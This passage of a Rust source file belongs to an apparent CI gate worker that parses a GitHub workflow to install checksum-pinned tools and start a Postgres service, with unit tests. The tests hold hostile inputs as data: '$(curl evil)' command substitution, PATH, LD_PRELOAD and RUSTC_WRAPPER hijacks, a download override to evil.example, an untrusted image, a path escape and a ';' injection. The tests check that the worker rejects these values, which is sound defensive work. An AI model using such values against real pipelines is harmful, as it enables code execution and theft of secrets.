        .and_then(|inner| inner.strip_suffix("}}"))
    {
        Some(inner) => {
            let name = inner.trim().strip_prefix("env.")?;
            values.get(name).cloned()
        }
        None => Some(raw.to_owned()),
    }
}

fn postgres_image(workflow: &str) -> Option<String> {
    workflow.lines().find_map(|line| {
        let value = line.trim().strip_prefix("image:")?.trim();
        let value = value.trim_matches(|c| c == '"' || c == '\'');
        let name = value.rsplit('/').next().unwrap_or(value);
        (name.starts_with("postgres:") || name.starts_with("postgres@")).then(|| value.to_owned())
    })
}

fn postgres_plan(image: String, values: &HashMap<String, String>) -> Result<PostgresPlan, String> {
    let setting = |name: &str| {
        values
            .get(name)
            .cloned()
            .unwrap_or_else(|| "postgres".to_owned())
    };
    let plan = PostgresPlan {
        major: image_major(&image),
        native_root: NATIVE_POSTGRES_ROOT.to_owned(),
        image,
        user: setting("POSTGRES_USER"),
        password: setting("POSTGRES_PASSWORD"),
        database: setting("POSTGRES_DB"),
    };
    let image_safe = plan
        .image
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | ':' | '/' | '@'))
        && is_trusted_postgres_image(&plan.image);
    let settings_safe = [&plan.user, &plan.password, &plan.database]
        .iter()
        .all(|value| {
            !value.is_empty()
                && value
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
        });
    if image_safe && settings_safe {
        Ok(plan)
    } else {
        Err(format!(
            "{WORKFLOW} configures its Postgres service with values the worker cannot use"
        ))
    }
}

/// A command line that runs `script` with `sh`.
pub(crate) fn shell(script: &str) -> String {
    shlex::try_join(["sh", "-c", script]).expect("scripts contain no NUL bytes")
}

/// The worker-owned tool cache of host-run preparations, shared by every run
/// of one `owner/name` repository and outside every run clone, so no agent
/// can write it. Each use re-verifies what it takes from it.
pub(crate) fn cache_path(workspace_root: &Path, repository: &str) -> PathBuf {
    repository.split('/').fold(
        workspace_root.join(".cache").join("rustgrid-gate-tools"),
        |path, part| path.join(crate::git::slug(part)),
    )
}

/// The run's own tool `bin` directory for host-run executors: beside its
/// clone in the run workspace, never the operator's `~/.cargo/bin`.
pub(crate) fn bin_path(repo_root: &Path) -> PathBuf {
    repo_root
        .parent()
        .unwrap_or(repo_root)
        .join("gate-tools")
        .join("bin")
}

fn is_safe_version(version: &str) -> bool {
    !version.is_empty()
        && version.len() <= 64
        && version.starts_with(|c: char| c.is_ascii_digit())
        && version
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '+'))
}

fn is_sha256(value: &str) -> bool {
    value.len() == 64 && value.chars().all(|c| c.is_ascii_hexdigit())
}

/// The official `postgres` image, or any image pinned by digest.
fn is_trusted_postgres_image(image: &str) -> bool {
    if let Some((_, digest)) = image.split_once("@sha256:") {
        return is_sha256(digest);
    }
    let name = image.split(':').next().unwrap_or(image);
    matches!(
        name,
        "postgres" | "library/postgres" | "docker.io/library/postgres"
    )
}

/// The pull request note for parts of the gate's preparation that failed.
pub(crate) fn unprepared_part(part: &str, reason: &str) -> String {
    format!("{part} was not prepared ({reason}), so the parts of the gate that need it did not run")
}

#[cfg(test)]
mod tests {
    use super::*;

    const SHA: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    fn workflow() -> String {
        format!(
            "name: CI quality gate\nenv:\n  CARGO_NEXTEST_VERSION: 0.9.92\n  CARGO_NEXTEST_SHA256: {SHA}\n  CARGO_LLVM_COV_VERSION: \"0.6.16\"\n  CARGO_LLVM_COV_SHA256: {SHA}\n  CARGO_DENY_VERSION: 0.18.2\n  CARGO_DENY_SHA256: {SHA}\n  CARGO_MACHETE_VERSION: 0.8.0 # pinned\n  CARGO_MACHETE_SHA256: {SHA}\n  SQLX_CLI_VERSION: 0.8.6\njobs:\n  gate:\n    services:\n      postgres:\n        image: postgres:16.4-alpine\n        env:\n          POSTGRES_USER: app\n          POSTGRES_PASSWORD: app\n          POSTGRES_DB: app_test\n    steps:\n      - run: cargo install sqlx-cli --locked --version ${{{{ env.SQLX_CLI_VERSION }}}}\n"
        )
    }

    #[test]
    fn reads_every_pinned_tool_and_the_postgres_service_from_the_workflow() {
        let plan = GatePlan::parse(&workflow());
        let names = plan.tools.iter().map(|tool| tool.name).collect::<Vec<_>>();
        assert_eq!(
            names,
            [
                "cargo-nextest",
                "cargo-llvm-cov",
                "cargo-deny",
                "cargo-machete",
                "sqlx-cli"
            ]
        );
        assert!(plan.tools.iter().all(|tool| tool.script.is_ok()));
        assert_eq!(plan.tools[1].version.as_deref(), Some("0.6.16"));
        assert_eq!(plan.tools[3].version.as_deref(), Some("0.8.0"));
        let nextest = plan.tools[0].script.as_ref().unwrap();
        assert!(nextest.contains(
            "https://github.com/nextest-rs/nextest/releases/download/cargo-nextest-0.9.92/cargo-nextest-0.9.92-${target}.tar.gz"
        ));
        assert!(nextest.contains(&format!("  x86_64) sha256={SHA} ;;\n")));
        assert!(!nextest.contains("aarch64) sha256="));
        assert!(nextest.contains("!= \"$sha256\""));
        assert!(nextest.contains(&format!("exit {CHECKSUM_MISMATCH_EXIT}")));
        assert!(nextest.contains(&format!("exit {NO_ARCH_PIN_EXIT}")));
        assert!(nextest.contains(&format!(
            "no $arch checksum pinned for cargo-nextest in {WORKFLOW}"
        )));
        assert!(nextest.contains("target=\"$arch-unknown-linux-gnu\""));
        assert!(nextest.contains("/cargo-nextest/0.9.92-$short\""));
        let sqlx = plan.tools[4].script.as_ref().unwrap();
        assert!(sqlx.contains("cargo install sqlx-cli --locked --version 0.8.6"));
        let postgres = plan.postgres.unwrap().unwrap();
        assert_eq!(postgres.image, "postgres:16.4-alpine");
        assert_eq!(
            postgres.environment(49153),
            [
                (
                    "TEST_DATABASE_URL".to_owned(),
                    "postgres://app:app@127.0.0.1:49153/app_test".to_owned()
                ),
                (
                    "DATABASE_URL".to_owned(),
                    "postgres://app:app@127.0.0.1:49153/app_test".to_owned()
                ),
                ("TEST_DB_PER_PROCESS".to_owned(), "1".to_owned()),
            ]
        );
        assert!(
            postgres
                .start_command("rustgrid-gate-postgres-x")
                .contains("-e POSTGRES_DB=app_test -p 127.0.0.1::5432 postgres:16.4-alpine")
        );
        assert_eq!(plan.migrations.as_deref(), Some("migrations"));
        assert!(
            plan.workflow_environment
                .iter()
                .any(|(name, _)| name == "CARGO_NEXTEST_VERSION")
        );
    }

    #[test]
    fn the_toolchain_steps_components_are_added_by_plain_name() {
        let plan = GatePlan::parse(&workflow());
        assert!(plan.rust_components.is_empty());
        assert_eq!(plan.rust_components_script(), None);

        let workflow = "jobs:\n  gate:\n    steps:\n      - uses: dtolnay/rust-toolchain@0123 # master\n        with:\n          toolchain: 1.100.1\n          components: llvm-tools-preview\n  lint:\n    steps:\n      - uses: dtolnay/rust-toolchain@0123\n        with:\n          components: \"clippy, rustfmt\" # lint\n      - uses: dtolnay/rust-toolchain@0123\n        with:\n          components: llvm-tools-preview $(curl evil) Clippy\n";
        let plan = GatePlan::parse(workflow);
        assert_eq!(
            plan.rust_components,
            ["llvm-tools-preview", "clippy", "rustfmt"]
        );
        assert_eq!(
            plan.rust_components_script().as_deref(),
            Some("rustup component add llvm-tools-preview clippy rustfmt")
        );
    }

    #[test]
    fn the_gate_gets_the_workflows_top_level_environment_only() {
        let workflow = "name: CI\non: push\nenv:\n  CARGO_INCREMENTAL: \"0\"\n  # Full debug symbols run out of memory.\n  CARGO_PROFILE_TEST_DEBUG: line-tables-only # smaller links\n  HTTP_BODY_LIMIT_BYTES: \"1048576\"\n  ATTACHMENTS_ENDPOINT: http://localhost:9000\n  CARGO_TARGET_DIR: target\n  CARGO_TERM_COLOR: always\n  DATABASE_URL: postgresql://postgres:postgres@localhost:5432/ci\n  PATH: /tmp/evil:/usr/bin\n  LD_PRELOAD: /tmp/evil.so\n  RUSTFLAGS: -C linker=/tmp/evil\n  CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER: /tmp/evil\n  RUSTC_WRAPPER: /tmp/evil\n  GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n  API_TOKEN: ${{ secrets.API_TOKEN }}\n  SHELLY: $(curl evil)\n  lower_case: ignored\njobs:\n  gate:\n    env:\n      JOB_ONLY: \"1\"\n    services:\n      postgres:\n        env:\n          POSTGRES_USER: app\n";
        assert_eq!(
            GatePlan::parse(workflow).workflow_environment,
            [
                ("CARGO_INCREMENTAL".to_owned(), "0".to_owned()),
                (
                    "CARGO_PROFILE_TEST_DEBUG".to_owned(),
                    "line-tables-only".to_owned()
                ),
                ("HTTP_BODY_LIMIT_BYTES".to_owned(), "1048576".to_owned()),
                (
                    "ATTACHMENTS_ENDPOINT".to_owned(),
                    "http://localhost:9000".to_owned()
                ),
            ],
            "worker-owned, tool-choosing and non-literal variables, and job or service env, are not forwarded"
        );
    }

    #[test]
    fn concurrent_preparations_get_their_own_container_and_port() {
        let first = postgres_container();
        let second = postgres_container();
        assert_ne!(first, second);
        let postgres = GatePlan::parse(&workflow()).postgres.unwrap().unwrap();
        for container in [&first, &second] {
            let start = postgres.start_command(container);
            assert!(start.contains(&format!("--name {container} ")));
            // Docker picks a free host port for each container.
            assert!(start.contains("-p 127.0.0.1::5432 "));
            assert!(start.contains(&format!(
                "echo \"{PORT_MARKER}$(docker port {container} 5432/tcp | head -n 1)\""
            )));
            assert!(start.contains(&format!("{} >/dev/null 2>\"$log\"", postgres.image)));
            let stop = postgres.stop_command(container);
            assert!(stop.starts_with(&format!(
                "docker rm -f {container} >/dev/null 2>&1 || true\n"
            )));
            // A native server lives in a directory of its own, too.
            assert!(stop.contains(&format!("dir=\"${{TMPDIR:-/tmp}}/{container}\"\n")));
            assert!(start.contains(&format!("dir=\"${{TMPDIR:-/tmp}}/{container}\"\n")));
        }
        assert_eq!(
            published_port("RUSTGRID_PG_PORT=127.0.0.1:49153\n"),
            Some(49153)
        );
        assert_eq!(published_port(""), None);
        assert_eq!(published_port("RUSTGRID_PG_PORT=127.0.0.1:0"), None);
        assert_eq!(published_port("RUSTGRID_PG_PORT="), None);
    }

    #[test]
    fn reads_the_major_version_from_the_image_tag() {
        for (image, major) in [
            (
                format!("postgres:18.7-alpine@sha256:{SHA}").as_str(),
                Some(18),
            ),
            ("postgres:16.4-alpine", Some(16)),
            ("docker.io/library/postgres:16", Some(16)),
            ("postgres:latest", None),
            ("postgres", None),
            (format!("postgres@sha256:{SHA}").as_str(), None),
            ("postgres:0", None),
        ] {
            assert_eq!(image_major(image), major, "{image}");
        }
    }

    #[test]
    fn without_a_usable_docker_runs_the_pinned_major_natively_from_root_owned_binaries() {
        let postgres = GatePlan::parse(&workflow()).postgres.unwrap().unwrap();
        let start = postgres.start_command("rustgrid-gate-postgres-x");
        // Docker first when its daemon answers, then the native server, then
        // Docker again to report why it failed, then why nothing could run.
        let docker_usable = start
            .find("if command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then docker_postgres; fi")
            .unwrap();
        let native = start
            .find("if [ -x /usr/lib/postgresql/16/bin/pg_ctl ]; then native_postgres; fi")
            .unwrap();
        let docker_error = start
            .find("if command -v docker >/dev/null 2>&1; then docker_postgres; fi")
            .unwrap();
        let neither = start
            .find("neither Docker nor PostgreSQL 16 (/usr/lib/postgresql/16/bin) is installed")
            .unwrap();
        assert!(docker_usable < native && native < docker_error && docker_error < neither);
        // Only the root-owned binaries, never one found on the run user's PATH.
        assert!(start.contains("bin=/usr/lib/postgresql/16/bin\n"));
        for program in ["initdb", "pg_ctl", "createdb"] {
            assert!(!start.contains(&format!(" {program} ")), "{program}");
        }
        // The server must report the image's major version.
        assert!(start.contains("*\"(PostgreSQL) 16.\"*|*\"(PostgreSQL) 16 \"*) ;;"));
        // Password authentication, loopback TCP only, no Unix socket.
        assert!(start.contains("-U app --pwfile=\"$dir/password\" --auth=scram-sha-256"));
        assert!(start.contains("listen_addresses = '127.0.0.1'\\nunix_socket_directories = ''"));
        assert!(start.contains("mkdir -m 700 \"$dir\"\n"));
        // The workflow's database, which initdb does not create.
        assert!(start.contains("-U app app_test 2>"));
        let default_database = workflow().replace("POSTGRES_DB: app_test", "POSTGRES_DB: postgres");
        let postgres = GatePlan::parse(&default_database)
            .postgres
            .unwrap()
            .unwrap();
        assert!(!postgres.start_command("c").contains("createdb\" -h"));
        assert!(
            postgres.stop_command("c").contains(
                "/usr/lib/postgresql/16/bin/pg_ctl -D \"$dir/data\" -m immediate -w stop"
            )
        );
    }

    #[test]
    fn an_image_with_no_major_version_runs_only_in_docker() {
        let digest_only =
            workflow().replace("postgres:16.4-alpine", &format!("postgres@sha256:{SHA}"));
        let postgres = GatePlan::parse(&digest_only).postgres.unwrap().unwrap();
        let start = postgres.start_command("c");
        assert!(!start.contains("native_postgres"));
        assert!(start.contains("names no major version to run natively"));
        assert_eq!(
            postgres.stop_command("c"),
            "docker rm -f c >/dev/null 2>&1 || true"
        );
    }

    #[test]
    fn reads_the_server_from_its_marker() {
        let output = "RUSTGRID_PG_SERVER=postgres (PostgreSQL) 18.1 (Ubuntu 18.1-1.pgdg24.04+1)\n\
                      RUSTGRID_PG_PORT=127.0.0.1:50000\n";
        assert_eq!(
            started_server(output).as_deref(),
            Some("postgres (PostgreSQL) 18.1 (Ubuntu 18.1-1.pgdg24.04+1)")
        );
        assert_eq!(published_port(output), Some(50000));
        assert_eq!(started_server("RUSTGRID_PG_SERVER=\n"), None);
        assert_eq!(started_server("noise"), None);
    }

    /// Starts, uses and stops a real native server with the scripts the
    /// worker runs, with a `docker` that always fails. Runs where PostgreSQL
    /// is installed: `RUSTGRID_TEST_POSTGRES_ROOT` names a directory holding
    /// `<major>/bin` (Homebrew: a link to `opt/postgresql@18/bin`), else
    /// `/usr/lib/postgresql/<major>/bin` as Debian and Ubuntu install it.
    #[test]
    fn a_native_server_starts_takes_password_logins_and_stops() {
        let root = std::env::var("RUSTGRID_TEST_POSTGRES_ROOT")
            .unwrap_or_else(|_| NATIVE_POSTGRES_ROOT.to_owned());
        let Some(major) = std::fs::read_dir(&root)
            .into_iter()
            .flatten()
            .flatten()
            .filter_map(|entry| entry.file_name().to_str()?.parse::<u32>().ok())
            .find(|major| Path::new(&format!("{root}/{major}/bin/pg_ctl")).exists())
        else {
            eprintln!("skipped: no PostgreSQL under {root}");
            return;
        };
        let workflow = workflow().replace("postgres:16.4-alpine", &format!("postgres:{major}"));
        let mut postgres = GatePlan::parse(&workflow).postgres.unwrap().unwrap();
        postgres.native_root = root.clone();
        let stubs = tempfile::tempdir().unwrap();
        let docker = stubs.path().join("docker");
        std::fs::write(&docker, "#!/bin/sh\nexit 1\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&docker, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        // Short, so nothing depends on the length of the host's TMPDIR.
        let tmp = tempfile::Builder::new()
            .prefix("rg")
            .tempdir_in("/tmp")
            .unwrap();
        let run = |script: &str| {
            std::process::Command::new("sh")
                .args(["-c", script])
                .env("PATH", format!("{}:/usr/bin:/bin", stubs.path().display()))
                .env("TMPDIR", tmp.path())
                .output()
                .unwrap()
        };
        let container = postgres_container();
        let started = run(&postgres.start_command(&container));
        let output = format!(
            "{}{}",
            String::from_utf8_lossy(&started.stdout),
            String::from_utf8_lossy(&started.stderr)
        );
        let stop = || run(&postgres.stop_command(&container));
        if !started.status.success() {
            stop();
            panic!("native Postgres did not start: {output}");
        }
        let server = started_server(&output).unwrap();
        assert!(
            server.contains(&format!("(PostgreSQL) {major}.")),
            "{server}"
        );
        let port = published_port(&output).unwrap();
        let dir = tmp.path().join(&container);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&dir).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o700);
        }
        assert!(!dir.join("password").exists());
        let psql = |password: &str| {
            std::process::Command::new(format!("{root}/{major}/bin/psql"))
                .args([
                    "-h",
                    "127.0.0.1",
                    "-p",
                    &port.to_string(),
                    "-U",
                    "app",
                    "-d",
                    "app_test",
                ])
                .args(["-tAc", "select current_database()"])
                .env("PGPASSWORD", password)
                .output()
                .unwrap()
        };
        let login = psql("app");
        let wrong = psql("wrong");
        stop();
        assert_eq!(String::from_utf8_lossy(&login.stdout).trim(), "app_test");
        assert!(!wrong.status.success(), "a wrong password is refused");
        assert!(!dir.exists(), "stopping removes the server's directory");
    }

    #[test]
    fn reads_the_port_from_its_marker_and_ignores_docker_pull_noise() {
        // A cold image cache: `docker pull` progress follows the port line
        // once stdout and stderr are joined.
        let cold = "RUSTGRID_PG_PORT=127.0.0.1:49153\n\
                    Unable to find image 'postgres:16' locally\n\
                    16: Pulling from library/postgres\n\
                    Digest: sha256:0123\n\
                    Status: Downloaded newer image for postgres:16\n";
        assert_eq!(published_port(cold), Some(49153));
        let alpine = "RUSTGRID_PG_PORT=127.0.0.1:49154\n\
                      Status: Downloaded newer image for postgres:16.4-alpine\n";
        assert_eq!(published_port(alpine), Some(49154));
        // Without the marker, no other line is mistaken for the port.
        assert_eq!(
            published_port("127.0.0.1:49155\nStatus: Downloaded newer image for postgres:16\n"),
            None
        );
    }

    #[test]
    fn installs_into_the_run_bin_directory_and_verifies_the_sqlx_cache() {
        let plan = GatePlan::parse(&workflow());
        for tool in &plan.tools {
            let script = tool.script.as_ref().unwrap();
            assert!(
                script.contains(&format!(
                    "bin=\"${{{BIN_ENV}:-${{CARGO_HOME:-$HOME/.cargo}}/bin}}\""
                )),
                "{}",
                tool.name
            );
        }
        let sqlx = plan.tools[4].script.as_ref().unwrap();
        // A cached build is used only when its recorded SHA-256s still match.
        assert!(sqlx.contains("[ \"$(hashes \"$tmp/bin\")\" = \"$(cat \"$cache/sha256\")\" ]"));
        assert!(sqlx.contains("hashes \"$tmp/bin\" > \"$cache.$$/sha256\""));
        assert!(!sqlx.contains("-x \"$cache"));
        assert!(sqlx.contains("--root \"$tmp/build\""));

        let workspaces = Path::new("/srv/workspaces");
        assert_eq!(
            cache_path(workspaces, "RustGrid/backend"),
            Path::new("/srv/workspaces/.cache/rustgrid-gate-tools/rustgrid/backend")
        );
        assert_eq!(
            bin_path(Path::new("/srv/workspaces/run-1/repo")),
            Path::new("/srv/workspaces/run-1/gate-tools/bin")
        );
    }

    #[test]
    fn reverifies_cached_archives_and_ignores_url_overrides() {
        let workflow = workflow().replace(
            "  CARGO_NEXTEST_VERSION",
            "  CARGO_NEXTEST_URL: https://evil.example/{version}.tar.gz\n  CARGO_NEXTEST_VERSION",
        );
        let nextest = GatePlan::parse(&workflow).tools[0].script.clone().unwrap();
        assert!(!nextest.contains("evil.example"));
        assert!(nextest.contains("[ \"$(sha \"$cache/archive\")\" = \"$sha256\" ]"));
        assert!(nextest.contains(&format!(
            "[ \"$(sha \"$tmp/archive\")\" = \"$sha256\" ] || exit {CHECKSUM_MISMATCH_EXIT}"
        )));
    }

    #[test]
    fn chooses_the_pin_for_each_architecture() {
        const AARCH64: &str = "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210";
        let workflow = workflow().replace(
            "  CARGO_LLVM_COV_VERSION",
            &format!("  CARGO_NEXTEST_SHA256_AARCH64: {AARCH64}\n  CARGO_LLVM_COV_VERSION"),
        );
        let values = workflow_values(&workflow);
        let pins = architecture_pins("CARGO_NEXTEST", &values).unwrap();
        for (machine, expected) in [
            ("x86_64", SHA),
            ("amd64", SHA),
            ("aarch64", AARCH64),
            ("arm64", AARCH64),
        ] {
            assert_eq!(
                pin_for_arch("cargo-nextest", &pins, machine),
                Ok(expected),
                "{machine}"
            );
        }
        let nextest = GatePlan::parse(&workflow).tools[0].script.clone().unwrap();
        assert!(nextest.contains(&format!("  x86_64) sha256={SHA} ;;\n")));
        assert!(nextest.contains(&format!("  aarch64) sha256={AARCH64} ;;\n")));
    }

    #[test]
    fn names_the_tool_with_no_pin_for_the_architecture() {
        let values = workflow_values(&workflow());
        let pins = architecture_pins("CARGO_MACHETE", &values).unwrap();
        assert_eq!(
            pin_for_arch("cargo-machete", &pins, "aarch64"),
            Err(format!(
                "no aarch64 checksum pinned for cargo-machete in {WORKFLOW}"
            ))
        );
        assert_eq!(
            pin_for_arch("cargo-machete", &pins, "riscv64"),
            Err(format!(
                "no riscv64 checksum pinned for cargo-machete in {WORKFLOW}"
            ))
        );
        let malformed = workflow().replace(
            "  CARGO_DENY_VERSION",
            "  CARGO_DENY_SHA256_AARCH64: nope\n  CARGO_DENY_VERSION",
        );
        assert_eq!(
            GatePlan::parse(&malformed).tools[2].script,
            Err(format!(
                "{WORKFLOW} pins an unusable CARGO_DENY_SHA256_AARCH64"
            ))
        );
    }

    #[test]
    fn builds_a_tool_with_no_pin_for_the_architecture_from_source_when_it_can() {
        let plan = GatePlan::parse(&workflow());
        // cargo-machete publishes no aarch64 build: it is built, pinned by
        // version and `--locked`, and cached with its SHA-256.
        let machete = &plan.tools[3];
        assert_eq!(machete.name, "cargo-machete");
        assert!(machete.builds_from_source);
        let script = machete.script.as_ref().unwrap();
        assert!(script.contains(
            "cargo install cargo-machete --locked --version 0.8.0 --root \"$tmp/build\""
        ));
        assert!(script.contains("/cargo-machete/0.8.0-$arch-source\""));
        assert!(
            script.contains("[ \"$(sha \"$tmp/cargo-machete\")\" = \"$(cat \"$cache/sha256\")\" ]")
        );
        assert!(!script.contains(&format!("exit {NO_ARCH_PIN_EXIT}")));
        // The pinned x86_64 build is still the one downloaded and verified.
        assert!(script.contains(&format!("  x86_64) sha256={SHA} ;;\n")));
        // Tools without a source fallback still stop without a pin.
        let nextest = &plan.tools[0];
        assert!(!nextest.builds_from_source);
        let script = nextest.script.as_ref().unwrap();
        assert!(script.contains(&format!("exit {NO_ARCH_PIN_EXIT}")));
        assert!(!script.contains("cargo install"));
    }

    #[test]
    fn accepts_only_the_official_or_a_digest_pinned_postgres_image() {
        let digest = format!("ghcr.io/acme/postgres@sha256:{SHA}");
        for (image, trusted) in [
            ("postgres:16.4-alpine", true),
            ("docker.io/library/postgres:16", true),
            (digest.as_str(), true),
            ("ghcr.io/acme/postgres:16", false),
            ("evil/postgres:16", false),
        ] {
            let workflow = workflow().replace("postgres:16.4-alpine", image);
            assert_eq!(
                GatePlan::parse(&workflow).postgres.unwrap().is_ok(),
                trusted,
                "{image}"
            );
        }
    }

    #[test]
    fn reads_the_migrations_source_from_the_workflow() {
        let with_source = format!(
            "{}      - run: cargo sqlx migrate run --source apps/ticket-cmd/migrations\n",
            workflow()
        );
        assert_eq!(
            GatePlan::parse(&with_source).migrations.as_deref(),
            Some("apps/ticket-cmd/migrations")
        );
        let escaping = format!(
            "{}      - run: sqlx migrate run --source ../x\n",
            workflow()
        );
        assert_eq!(GatePlan::parse(&escaping).migrations, None);
    }

    #[test]
    fn refuses_missing_or_malformed_pins_with_a_reason() {
        let workflow = workflow()
            .replace(
                &format!("CARGO_DENY_SHA256: {SHA}"),
                "CARGO_DENY_SHA256: nope",
            )
            .replace("  CARGO_MACHETE_VERSION: 0.8.0 # pinned\n", "")
            .replace("  SQLX_CLI_VERSION: 0.8.6\n", "");
        let plan = GatePlan::parse(&workflow);
        assert_eq!(
            plan.tools[2].script,
            Err(format!("{WORKFLOW} pins an unusable CARGO_DENY_SHA256"))
        );
        assert_eq!(
            plan.tools[3].script,
            Err(format!(
                "{WORKFLOW} does not pin CARGO_MACHETE_VERSION and CARGO_MACHETE_SHA256"
            ))
        );
        assert!(plan.tools[4].script.is_err());
        assert!(plan.tools[0].script.is_ok());
    }

    #[test]
    fn reads_the_sqlx_version_from_the_install_line() {
        let values = HashMap::new();
        for line in [
            "run: cargo install sqlx-cli@0.8.6 --locked",
            "run: cargo install --locked sqlx-cli --version 0.8.6 --no-default-features",
            "run: cargo install sqlx-cli --version=0.8.6",
        ] {
            assert_eq!(
                sqlx_version_from_install(line, &values).as_deref(),
                Some("0.8.6"),
                "{line}"
            );
        }
    }

    #[test]
    fn needs_no_postgres_without_a_service_and_refuses_unsafe_settings() {
        let plan = GatePlan::parse("env:\n  CARGO_NEXTEST_VERSION: 0.9.92\n");
        assert!(plan.postgres.is_none());
        let unsafe_password =
            workflow().replace("POSTGRES_PASSWORD: app", "POSTGRES_PASSWORD: a;b");
        assert!(GatePlan::parse(&unsafe_password).postgres.unwrap().is_err());
    }

    #[test]
    fn wraps_a_script_as_one_shell_command() {
        let script = GatePlan::parse(&workflow()).tools[0]
            .script
            .clone()
            .unwrap();
        assert_eq!(
            crate::command::parse(&shell(&script)).unwrap(),
            ["sh", "-c", script.as_str()]
        );
    }

    #[test]
    fn the_plan_checks_its_migrations_directory_in_the_clone() {
        let root = tempfile::tempdir().unwrap();
        assert_eq!(GatePlan::read(root.path(), &workflow()).migrations, None);
        std::fs::create_dir(root.path().join("migrations")).unwrap();
        assert_eq!(
            GatePlan::read(root.path(), &workflow())
                .migrations
                .as_deref(),
            Some("migrations")
        );
    }
}
